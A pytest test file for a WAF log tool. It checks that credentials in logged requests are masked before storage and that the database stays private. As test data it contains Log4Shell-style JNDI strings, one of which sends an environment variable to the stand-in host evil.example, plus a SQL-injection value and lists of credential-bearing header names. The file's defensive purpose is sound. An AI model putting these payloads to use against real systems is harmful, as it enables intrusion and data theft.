"""Sessions, tokens and passwords of the requests must not get into the database."""

import hashlib
import json
import os
import sqlite3
import stat
import subprocess
import sys
import time
from contextlib import contextmanager

import pytest

from oas_waf_control import db
from oas_waf_control.config import Settings
from oas_waf_control.db import Store
from oas_waf_control.ingest import LogFollower
from oas_waf_control.log_secrets import header_for_log, line_for_storage, query_for_log, url_for_log
from support import ev, insert_agent_line, insert_event

SECRET = "Zm9yLXRoZS10ZXN0"


def line(headers="", query="", **more):
    return json.dumps(
        {
            "eventTime": "2099-01-01T00:00:00.000",
            "eventName": "Web Request",
            "eventAudience": "Security",
            "eventData": {"httpUriPath": "/a", "httpUriQuery": query, "httpRequestHeaders": headers, **more},
        }
    )


def stored_headers(text):
    return json.loads(line_for_storage(text))["eventData"]["httpRequestHeaders"]


@pytest.mark.parametrize(
    "name",
    ["authorization", "Proxy-Authorization", "cookie", "Set-Cookie", "x-api-key", "X-ApiKey", "x-csrf-token"]
    + ["Private-Token", "X-Vault-Token", "CF-Access-Client-Secret", "Cf-Access-Jwt-Assertion", "X-Auth-Key"]
    + ["X-Session-Id", "x-amz-credential", "X-Auth", "X-API_Key", "X-Authentication"]
    + ["X-CSRF", "X-XSRF", "Ocp-Apim-Subscription-Key", "x-functions-key", "X-Access-Key"],
)
def test_headers_with_credentials(name):
    assert header_for_log(name, "abc") == "***"


@pytest.mark.parametrize(
    "name", ["host", ":authority", "x-author", "foo-x-auth", "user-agent", "x-forwarded-for", "sec-websocket-key"]
)
def test_other_headers_stay(name):
    assert header_for_log(name, "abc") == "abc"


def test_address_in_a_header():
    assert header_for_log("Referer", "https://a.b/c?token=x&d=1#e") == "https://a.b/c?token=***&d=1#e"


@pytest.mark.parametrize(
    "query, expected",
    [
        ("", ""),
        ("a=1&b", "a=1&b"),
        ("auth=QmFz=&a=1&Access_Token=x", "auth=***&a=1&Access_Token=***"),
        ("author=me&tokens=3&page_token", "author=me&tokens=3&page_token"),
        ("password=&token", "password=***&token"),
    ],
)
def test_query(query, expected):
    assert query_for_log(query) == expected


@pytest.mark.parametrize(
    "name",
    ["%61uth", "access%5ftoken", "access-token", "token[]", "auth[0]", "user[password]", "user%5Bpassword%5D"]
    + ["user.password", "jsessionid", "PHPSESSID", "sid", "csrf_token", "csrfmiddlewaretoken", "X-Amz-Signature"]
    + ["sig", "X-Amz-Security-Token", "client-secret", "x-api-key", "pwd", "a%2bauth", "auth%2b1"]
    + ["_csrf", "XSRF", "password_confirmation", "password1", "secretKey", "secret_key", "access-key"]
    + ["client_assertion"],
)
def test_names_of_parameters(name):
    assert query_for_log(f"{name}=abc&b=1") == f"{name}=***&b=1"


@pytest.mark.parametrize(
    "name", ["author", "tokens", "sidebar", "design", "session_count", "%", "%4", "%zz", "[", "a[b"]
)
def test_names_of_other_parameters(name):
    assert query_for_log(f"{name}=abc") == f"{name}=abc"


@pytest.mark.parametrize(
    "query, expected",
    [
        ("page=1;auth=x&b=2", "page=1;auth=***&b=2"),
        ("v=1?auth=x", "v=1?auth=***"),
        ("auth=x;y?z&b=2", "auth=***&b=2"),  # these characters may be part of the value
        ("a=1;b=2?c&&;d", "a=1;b=2?c&&;d"),
        ("next=https://me:x@a.b/c&d=1", "next=https://***@a.b/c&d=1"),
        ("a=http://a.b&next=https://me:x@c.d/e", "a=http://a.b&next=https://***@c.d/e"),
        ("a=http://a.b&email=me@c.d", "a=http://a.b&email=me@c.d"),
    ],
)
def test_other_separators(query, expected):
    assert query_for_log(query) == expected


@pytest.mark.parametrize(
    "url, expected",
    [
        ("/a/token=b", "/a/token=b"),
        ("/a;b?auth=x", "/a;b?auth=***"),
        ("/a;jsessionid=x?b=1&c=2", "/a;jsessionid=***&c=2"),
        ("/a?b=1#access_token=x&c=2", "/a?b=1#access_token=***&c=2"),
        ("https://me:x@y@a.b/c@d", "https://***@a.b/c@d"),
        ("https://a.b/c@d ://", "https://a.b/c@d ://"),
        ("/a#access_token=x&b=1", "/a#access_token=***&b=1"),
        ("http://a://me:x@b/c", "http://a://***@b/c"),
        ("https://me:x&y;z@a.b/c", "https://***@a.b/c"),
        ("/a?a=http://a.b&email=me@c.d", "/a?a=http://a.b&email=me@c.d"),
    ],
)
def test_urls(url, expected):
    assert url_for_log(url) == expected


def test_the_path_of_a_line():
    text = line(httpUriPath=f"/a;b?auth={SECRET}")
    assert json.loads(line_for_storage(text))["eventData"]["httpUriPath"] == "/a;b?auth=***"


@pytest.mark.parametrize(
    "headers, expected",
    [
        ("[cookie: a=1, note: hi, b=SECRET; host: x]", "[cookie: ***; host: x]"),
        ("[cookie: a=1; auth: SECRET; host: x]", "[cookie: ***; host: x]"),  # the names are in order
        ("[cookie: a=1; note: hi; session=SECRET; host: x]", "[cookie: ***; note: hi; session=***; host: x]"),
        ("[x_api_key: a; b: SECRET; z: 1]", "[x_api_key: ***; z: 1]"),
        ("[accept: a; zz: 1; authorization: SECRET]", "[accept: a; zz: 1; authorization: ***]"),
        ("Host: x\r\nCookie: a=1; note: hi, b: SECRET\r\nAccept: b\r\n", "Host: x\r\nCookie: ***\r\nAccept: b\r\n"),
        ("Host: x, Cookie: a=1; note: SECRET, Accept: b", "Host: x, Cookie: ***, Accept: b"),
        (
            "[host: x; referer: https://a.b/c?x=1, y: 2&token=SECRET]",
            "[host: x; referer: https://a.b/c?x=1, y: 2&token=***]",
        ),
    ],
)
def test_text_in_a_value_that_looks_like_a_header(headers, expected):
    assert stored_headers(line(headers)) == expected


def test_headers_as_the_agent_writes_them():
    text = line(f"[accept: */*; authorization: Bearer {SECRET}; cookie: a=1; session={SECRET}; host: x.y; x-z: 1]")
    assert stored_headers(text) == "[accept: */*; authorization: ***; cookie: ***; host: x.y; x-z: 1]"


def test_secret_header_at_the_end():
    assert stored_headers(line(f"[accept: */*; cookie: a={SECRET}]")) == "[accept: */*; cookie: ***]"


def test_headers_of_the_other_parts_of_the_agent():
    assert (
        stored_headers(line(f"Host: x.y, Cookie: a={SECRET}, b=2, Accept: */*"))
        == "Host: x.y, Cookie: ***, Accept: */*"
    )
    assert stored_headers(line(f"Host: x.y\r\nCookie: a={SECRET}\r\nAccept: */*\r\n")) == (
        "Host: x.y\r\nCookie: ***\r\nAccept: */*\r\n"
    )


def test_quotes_and_backslashes_in_a_header():
    text = line(
        f'[cookie: a="{SECRET}\\"; b={SECRET}; user-agent: "x\\y"]', matchedSample='x", "httpRequestHeaders": "'
    )
    assert SECRET not in line_for_storage(text)
    before, after = json.loads(text), json.loads(line_for_storage(text))
    assert after["eventData"].pop("httpRequestHeaders") == '[cookie: ***; user-agent: "x\\y"]'
    del before["eventData"]["httpRequestHeaders"]
    assert after == before


def test_a_line_that_is_cut():
    assert SECRET not in line_for_storage(line(f"[cookie: a={SECRET}; host: x]").split("; host")[0])


def test_a_header_text_that_cannot_be_read_is_not_kept():
    assert line_for_storage(f'{{"httpRequestHeaders": "\\q {SECRET}"}}') == '{"httpRequestHeaders": "***"}'


JWT = "eyJhbGci" * 40


@pytest.mark.parametrize(
    "headers",
    [
        "[host: a.b; x-original-url: " + f"/import?repo=https://oauth2:{JWT}"[:200] + "]",
        "[host: a.b; referer: " + f"https://oauth2:{JWT}"[:200] + "; x-z: 1]",
        ("[a: " + "x" * 1450 + f"; referer: https://oauth2:{JWT}")[:1536],
        ("Host: a.b, A: " + "x" * 1450 + f", Referer: https://oauth2:{JWT}")[:1536],
    ],
)
def test_a_password_in_an_address_that_older_agents_cut(headers):
    assert "eyJ" not in line_for_storage(line(headers))
    assert "://***" in line_for_storage(line(headers))


def test_the_agent_counts_bytes():
    value = f"/ä€?repo=https://oauth2:{JWT}".encode()[:200].decode()
    query = (f"ä€={'x' * 1450}&repo=https://oauth2:{JWT}").encode()[:1536].decode()
    text = line(f"[a: {value}; b: c]", query, httpUriPath=f"/a;{query}"[:1530])
    assert "eyJ" not in line_for_storage(text)


def test_a_password_in_a_query_that_older_agents_cut():
    query = ("pad=" + "x" * 1450 + f"&repo=https://oauth2:{JWT}")[:1536]
    assert "eyJ" not in line_for_storage(line(query=query, httpUriPath=f"/a;b?{query}"[:1536]))


def test_addresses_with_a_port_stay():
    for address in (
        "http://a.b:8080",
        "http://[2001:db8::1]:80",
        "http://[2001:db8::1]",
        "${jndi:ldap://192.0.2.1:1389}",
    ):
        text = line(f"[host: x; referer: {address}]", f"a={address}")
        assert line_for_storage(text) == text
    text = line("[referer: http://a.b/" + "x" * 160 + "?a=http://a.b:8080" + "]", ("x" * 1518 + "http://a.b:80800"))
    assert line_for_storage(text) == text


def test_the_host_of_an_attack_stays():
    for attack in ("${jndi:ldap://${env:USER}.evil.example:1389}", "${jndi:ldap://evil.example:1389}"):
        text = line(f"[a: {attack}{'A' * 200}]", attack + "A" * 1500)
        assert line_for_storage(text) == text


@pytest.mark.parametrize(
    "end", ["&url=http://a.b:8080&foo=bar", "&url=http://a.b&ref=foo:bar", "&url=https://***@a.b:8080&foo=bar:x"]
)
def test_what_follows_an_address_in_a_long_query_stays(end):
    query = "pad=" + "x" * (1532 - len(end)) + end
    headers = f"[host: x; referer: https://a.b/?{query[-188:]}]"
    text = line(headers, query, httpUriPath=f"/a;{query}")
    assert line_for_storage(text) == text


@pytest.mark.parametrize(
    "piece",
    ["://", "://:", "://@", "://a:b@", "://a:", "://a:b", "://a:1", "://a:}", "a:", "&", ";", "?", "%", "[", "; a: "],
)
def test_long_lines_take_linear_time(piece):
    text = piece * (300_000 // len(piece))
    start = time.perf_counter()
    line_for_storage(line(f"[a: {text}]", text, httpUriPath=text))
    assert time.perf_counter() - start < 5


def test_other_lines_stay_exactly_the_same():
    for text in ("", "the agent has started", '{"a":  1}', line("[host:  x]", "id=1' or 1=1--")):
        assert line_for_storage(text) == text
    done = line_for_storage(line(f"[cookie: {SECRET}]", f"auth={SECRET}"))
    assert line_for_storage(done) == done


def everything(path):
    connection = sqlite3.connect(path)
    try:
        return "\n".join(connection.iterdump())
    finally:
        connection.close()


@contextmanager
def an_earlier_version(store):
    """What is stored in here is stored as by a version that knows nothing of the cleaning."""
    keys = "SELECT key, value FROM state WHERE key LIKE '%masked_id'"
    before = store._q(keys, [])
    yield
    store._db.execute("DELETE FROM state WHERE key LIKE '%masked_id'")
    store._db.executemany("INSERT INTO state (key, value) VALUES (?, ?)", [tuple(row) for row in before])


def test_the_log_follower_stores_no_credentials(tmp_path):
    path = str(tmp_path / "t.db")
    store = Store(path)
    text = line(f"[cookie: {SECRET}; host: x]", f"auth={SECRET}&page=2")
    settings = Settings(base_url="https://appsec.example.com", docker_host="tcp://socket-proxy:2375")
    follower = LogFollower(settings, store)
    follower._handle_lines([f"2026-12-25T10:00:00.000000000Z {text}"])
    follower._handle_lines([f"2026-12-25T10:00:00.000000000Z {text}"])  # read again: still the same line
    events = store.get_events([1, 2])
    assert list(events) == [1] and events[1].query == "auth=***&page=2"
    assert "host: x" in events[1].raw
    store.close()
    assert SECRET not in everything(path)


def test_a_line_stored_by_an_earlier_version_is_not_stored_again(tmp_path):
    path = str(tmp_path / "t.db")
    store = Store(path)
    text = line(f"[cookie: {SECRET}; host: x]")
    docker_line = f"2026-12-25T10:00:00.000000000Z {text}"
    with an_earlier_version(store):
        insert_event(
            store, "2026-12-25T10:00:00.000000000Z", hashlib.sha256(docker_line.encode()).hexdigest(), ev(raw=text)
        )
    store.close()
    store = Store(path)
    settings = Settings(base_url="https://appsec.example.com", docker_host="tcp://socket-proxy:2375")
    LogFollower(settings, store)._handle_lines([docker_line])
    assert store._q("SELECT count(*) FROM events", [])[0][0] == 1
    store.close()


def test_what_earlier_versions_stored_is_cleaned(tmp_path):
    path = str(tmp_path / "t.db")
    store = Store(path)
    text = line(f"[cookie: {SECRET}; host: x]", f"auth={SECRET}")
    with an_earlier_version(store):
        for i in range(7):
            insert_event(store, "t", f"h{i}", ev(raw=text, query=f"auth={SECRET}"))
            insert_agent_line(store, "t", f"h{i}", "2099-01-01T00:00:00.000", "security", "Web Request", "Info", text)
        insert_event(store, "t", "plain", ev(query="id=1"))
        insert_event(store, "t", "path", ev(path=f"/a;b?auth={SECRET}"))
    store.close()

    store = Store(path)
    assert store.get_events([1])[1].query == "auth=***"
    assert "host: x" in store.get_events([7])[7].raw
    assert store.get_events([8])[8].query == "id=1"
    assert store.get_events([9])[9].path == "/a;b?auth=***"
    assert SECRET not in everything(path)
    # nor in pages of the file that are no longer used, or in the write-ahead log
    for name in os.listdir(tmp_path):
        assert SECRET.encode() not in (tmp_path / name).read_bytes(), name

    with an_earlier_version(store):
        insert_event(store, "t", "later", ev(raw=text))  # as an older version would write it
    store.close()
    Store(path).close()
    assert SECRET not in everything(path)


def wal_has_secret(tmp_path):
    return any(SECRET.encode() in (tmp_path / name).read_bytes() for name in os.listdir(tmp_path))


def test_an_interrupted_cleaning_continues(tmp_path, monkeypatch):
    path = str(tmp_path / "t.db")
    store = Store(path)
    text = line(f"[cookie: {SECRET}; host: x]")
    with an_earlier_version(store):
        for i in range(5):
            insert_event(store, "t", f"h{i}", ev(raw=text))
    store.close()
    monkeypatch.setattr(db, "MASK_BATCH", 2)
    seen = []

    def stops(raw):
        seen.append(raw)
        if len(seen) == 4:
            raise KeyboardInterrupt
        return line_for_storage(raw)

    monkeypatch.setattr(db, "line_for_storage", stops)
    with pytest.raises(KeyboardInterrupt):
        Store(path)
    monkeypatch.setattr(db, "line_for_storage", lambda raw: seen.append(raw) or line_for_storage(raw))
    seen.clear()
    Store(path).close()
    assert len(seen) == 3  # not the first two again
    assert not wal_has_secret(tmp_path)
    seen.clear()
    Store(path).close()
    assert seen == []


def test_old_text_goes_from_the_files_once_no_reader_holds_it(tmp_path):
    path = str(tmp_path / "t.db")
    store = Store(path)
    with an_earlier_version(store):
        insert_event(store, "t", "h", ev(raw=line(f"[cookie: {SECRET}; host: x]")))
    store.close()
    reader = sqlite3.connect(path, isolation_level=None)
    reader.execute("BEGIN")
    reader.execute("SELECT raw FROM events").fetchall()
    store = Store(path)
    assert wal_has_secret(tmp_path)  # the reader still sees the old state
    reader.execute("COMMIT")
    store._db.close()  # as if the UI was killed: no clean end
    os.sync()
    holder = sqlite3.connect(path)  # keeps the last connection from cleaning up in place of the UI
    holder.execute("SELECT count(*) FROM events").fetchall()
    store = Store(path)
    assert not wal_has_secret(tmp_path)
    store.close()
    holder.close()
    reader.close()


def test_what_the_log_follower_stored_is_not_looked_at_again(tmp_path, monkeypatch):
    path = str(tmp_path / "t.db")
    store = Store(path)
    settings = Settings(base_url="https://appsec.example.com", docker_host="tcp://socket-proxy:2375")
    LogFollower(settings, store)._handle_lines([f"2026-12-25T10:00:00.000000000Z {line('[host: x]')}"])
    store.close()
    seen = []
    monkeypatch.setattr(db, "line_for_storage", lambda raw: seen.append(raw) or raw)
    Store(path).close()
    assert seen == []


def test_files_beside_a_database_of_somebody_else(tmp_path, monkeypatch):
    path = tmp_path / "t.db"
    path.touch()
    path.chmod(0o664)
    chmod = os.chmod

    def refused(name, mode):
        if name == str(path):
            raise PermissionError(name)
        chmod(name, mode)

    monkeypatch.setattr(os, "chmod", refused)
    store = Store(str(path))
    modes = {name: stat.S_IMODE(os.stat(tmp_path / name).st_mode) for name in os.listdir(tmp_path)}
    store.close()
    assert modes == {"t.db": 0o664, "t.db-wal": 0o600, "t.db-shm": 0o600}


def test_another_process_does_not_take_the_log_of_the_running_ui(tmp_path):
    """SQLite deletes the write-ahead log with the last user of the database. The UI is one as long as it has its lock,
    and that is gone as soon as the process closes the file by itself."""
    path = str(tmp_path / "t.db")
    store = Store(path)
    other = "import sqlite3, sys; db = sqlite3.connect(sys.argv[1]); print(db.execute('SELECT count(*) FROM events').fetchone()[0])"
    for i in range(3):
        insert_event(store, "t", f"h{i}", ev())
        seen = subprocess.run([sys.executable, "-c", other, path], capture_output=True, text=True, check=True)
        assert seen.stdout.strip() == str(i + 1)
        assert os.path.exists(f"{path}-wal")
    store.close()


def test_a_full_disk_does_not_keep_the_ui_from_starting(tmp_path, monkeypatch, caplog):
    path = str(tmp_path / "t.db")
    store = Store(path)
    text = line(f"[cookie: {SECRET}; host: x]")
    with an_earlier_version(store):
        for i in range(3):
            insert_event(store, "t", f"h{i}", ev(raw=text))
    store.close()
    monkeypatch.setattr(db, "MASK_BATCH", 1)
    mask_table = Store._mask_table

    def full(self, table, *more):
        if table == "agent_log":
            raise sqlite3.OperationalError("database or disk is full")
        return mask_table(self, table, *more)

    def full_at_once(self, *more):
        raise sqlite3.OperationalError("database or disk is full")

    for error in (full_at_once, full):
        monkeypatch.setattr(Store, "_mask_table", error)
        store = Store(path)
        assert "next start" in caplog.text
        caplog.clear()
        insert_event(store, "t", error.__name__, ev())  # must not make the next start skip the others
        store.close()
    monkeypatch.setattr(Store, "_mask_table", mask_table)
    Store(path).close()
    assert SECRET not in everything(path)
    assert not wal_has_secret(tmp_path)


def test_a_damaged_page_does_not_keep_the_ui_from_starting(tmp_path, caplog):
    path = tmp_path / "t.db"
    store = Store(str(path))
    with an_earlier_version(store):
        for i in range(300):
            insert_event(store, "t", f"h{i}", ev(raw=line("[host: x]", "a" * 3000)))
    store._fill_override()  # reads new rows at every start, also before
    page = store._q("PRAGMA page_size", [])[0][0]
    leaf = store._q("SELECT pageno FROM dbstat WHERE name = 'events' AND pagetype = 'leaf' ORDER BY pageno", [])[20][0]
    store.close()
    with path.open("r+b") as file:
        file.seek((leaf - 1) * page)
        file.write(bytes(page))
    store = Store(str(path))
    assert "malformed" in caplog.text
    insert_event(store, "t", "later", ev())
    store.close()


def test_hidden_groups_stay_hidden(tmp_path):
    path = str(tmp_path / "t.db")
    store = Store(path)
    for i in (1, 2):
        store.add_hide("group", ("a.b", f"/p;jsessionid={SECRET}{i}", "SQL", "q"), "", "noise", "admin")
        with an_earlier_version(store):
            insert_event(store, "t", f"h{i}", ev(path=f"/p;jsessionid={SECRET}{i}"))
    latest = store.hides()[0].upto_id
    store.close()
    store = Store(path)
    assert [(hide.path, hide.upto_id) for hide in store.hides()] == [("/p;jsessionid=***", latest)]
    store.close()
    assert SECRET not in everything(path)
    assert not wal_has_secret(tmp_path)


def test_a_newer_hide_is_not_replaced_by_an_older_one(tmp_path):
    path = str(tmp_path / "t.db")
    store = Store(path)
    store.add_hide("group", ("a.b", f"/p;jsessionid={SECRET}", "SQL", "q"), "", "bad_actor", "old")
    insert_event(store, "t", "h", ev())
    store.add_hide("group", ("a.b", "/p;jsessionid=***", "SQL", "q"), "", "noise", "new")
    store.add_hide("group", ("a.b", f"/p;jsessionid={SECRET}", "SQL", "other"), "", "noise", "other")
    store.close()
    store = Store(path)
    assert {(hide.path, hide.matched_parameter, hide.created_by) for hide in store.hides()} == {
        ("/p;jsessionid=***", "q", "new"),
        ("/p;jsessionid=***", "other", "other"),
    }
    store.close()


def test_only_the_ui_can_read_the_database(tmp_path):
    path = tmp_path / "t.db"
    path.touch(0o644)
    path.chmod(0o644)
    store = Store(str(path))
    insert_event(store, "t", "h", ev())
    modes = {name: stat.S_IMODE(os.stat(tmp_path / name).st_mode) for name in os.listdir(tmp_path)}
    store.close()
    assert set(modes.values()) == {0o600}, modes
